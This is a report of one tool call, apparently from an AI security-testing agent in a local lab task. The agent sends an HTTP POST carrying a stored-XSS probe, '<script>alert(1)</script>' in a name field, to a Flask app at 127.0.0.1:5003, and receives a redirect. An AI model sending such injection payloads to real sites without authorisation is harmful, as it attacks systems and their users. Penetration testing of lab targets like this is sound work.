# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-5
- **Call ID**: 3KuqNs8OCtFAykD4QnjtZ26w198

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYe3A.a9JRXFGn7tOTwSdi0O5wJK1_Q2E'
https: auto
method: POST
post-params: name=<script>alert(1)</script>&email=xss@test.com&amount=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/add_transaction
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_transaction)
[info] request packet (556 bytes):
POST /add_transaction HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYe3A.a9JRXFGn7tOTwSdi0O5wJK1_Q2E
Content-Type: application/x-www-form-urlencoded
Content-Length: 74

name=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&email=xss%40test.com&amount=1
[info] remote 127.0.0.1:5003 is open
[info] dns: 163ns, connect: 175.86µs, server: 18.167223ms, total: 29.142432ms
[info] response: HTTP/1.1 302 FOUND (body size: 213)
[info] response packet [size:429] saved to /home/djx/yakit-projects/temp/http-response-1406586678.txt
[info] response packet (429 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.6 Python/3.8.17
Date: Tue, 15 Dec 2026 13:49:23 GMT
Content-Type: text/html; charset=utf-8
Location: /transactions
Vary: Cookie
Connection: close
Content-Length: 213

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/transactions">/transactions</a>. If not, click the link.

``````````

## STDERR

(empty)
